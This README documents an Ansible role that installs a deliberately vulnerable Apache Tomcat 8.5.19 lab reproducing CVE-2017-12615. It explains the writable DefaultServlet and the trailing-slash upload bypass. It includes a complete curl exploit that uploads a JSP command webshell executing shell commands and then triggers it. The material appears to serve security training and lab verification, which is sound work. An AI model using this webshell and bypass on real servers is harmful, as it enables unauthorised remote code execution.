# tomcat_cve_2017_12615 — Apache Tomcat JSP upload via HTTP PUT (RCE)

Native (no-Docker) Ansible role that installs an intentionally vulnerable **Apache
Tomcat 8.5.19** and reproduces **CVE-2017-12615** (CWE-434, unrestricted file
upload → remote code execution). Native equivalent of Vulhub's
[`tomcat/CVE-2017-12615`](https://github.com/vulhub/vulhub/tree/master/tomcat/CVE-2017-12615)
container (`vulhub/tomcat:8.5.19`).

## What makes it exploitable

Two conditions, both reproduced from the Vulhub setup:

1. **The DefaultServlet is made writable.** Vulhub's Dockerfile inserts
   `<init-param><param-name>readonly</param-name><param-value>false</param-value></init-param>`
   into the DefaultServlet block in `conf/web.xml`. This role applies the same
   edit (before the DefaultServlet's `<load-on-startup>1</load-on-startup>` line).
   With `readonly=false`, the DefaultServlet honours HTTP `PUT` and writes the
   request body into the web root.
2. **The `.jsp` write-suffix filter is bypassable in this Tomcat line.** Tomcat
   refuses to write a name ending in `.jsp`, but a **trailing slash** on the
   request path (`PUT /poc.jsp/`) sidesteps the check — the file still lands as
   `poc.jsp`. Jasper then compiles and executes it on the follow-up `GET`. Later
   8.5.x releases fixed this, which is why the role pins and asserts **8.5.19**.

The uploaded JSP runs as the unprivileged **`tomcat`** service account, so the
RCE proof lands as `tomcat` (a realistic foothold for onward privesc / lateral
movement).

## Ground-truth exploit

```bash
# 1) Upload a JSP command webshell. The trailing slash on the URL is the bypass.
curl -s -X PUT --data-binary '<%@ page import="java.io.*" %><%
String c = request.getParameter("cmd");
if (c != null) {
  Process p = Runtime.getRuntime().exec(new String[]{"/bin/sh","-c",c});
  BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
  String l; while ((l = br.readLine()) != null) { out.println(l); }
}
%>' "http://TARGET:8080/poc.jsp/"

# 2) Trigger it.
curl -s "http://TARGET:8080/poc.jsp?cmd=id"
```

**Success signal:** the response contains `uid=` (output of `id`), e.g.
`uid=997(tomcat) gid=997(tomcat) groups=997(tomcat)`.

A refused upload (HTTP `405`/`409`) means the DefaultServlet is read-only or the
Tomcat line has the suffix-filter fix — i.e. not vulnerable.

## Verify

```bash
./verify.sh <target_host> [port]      # default port 8080
# → PASS  tomcat_cve_2017_12615  <host>:8080  (PUT 201, signal: uid=)
```

The role also fires this exploit against `127.0.0.1` at the end of
`tasks/main.yml` and `assert`s the `uid=` signal, so a bad deploy fails loudly.

## Provenance (Vulhub → native)

| Vulhub | Native role |
|---|---|
| `vulhub/tomcat:8.5.19` image | Tomcat 8.5.19 from `archive.apache.org`, run under OpenJDK 11 |
| Dockerfile `sed` inserting `readonly=false` before `<load-on-startup>1` | `replace` task inserting the same `<init-param>` in `conf/web.xml` |
| container `:8080` | HTTP connector `:8080` (stock `server.xml`) |
| `docker-compose up` | `tomcat-vuln.service` systemd unit (`catalina.sh run`, `Type=simple`) |

## Notes

- **JVM role.** Needs a JRE/JDK (this role installs `openjdk-11-jdk-headless`)
  and a bigger flavor than the PHP-light roles. Tomcat 8.5.19 runs fine on
  Java 11.
- **Version is load-bearing.** The role reads `bin/version.sh` and asserts
  `Apache Tomcat/8.5.19` before wiring the vuln — the trailing-slash bypass does
  not exist on later 8.5.x lines even with `readonly=false`.
